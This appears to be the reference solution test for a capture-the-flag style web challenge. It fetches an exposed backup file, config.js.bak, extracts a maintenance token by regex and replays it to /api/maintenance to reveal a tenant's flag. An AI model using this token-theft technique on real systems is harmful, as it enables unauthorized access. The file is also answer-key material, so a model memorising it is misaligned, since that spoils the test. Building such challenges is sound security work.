import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const token = /maintenanceToken: "(\w+)"/.exec((await c.get('/files/config.js.bak')).text)![1]!;
  const r = await c.req('/api/maintenance', { headers: { 'x-maintenance-token': token } });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
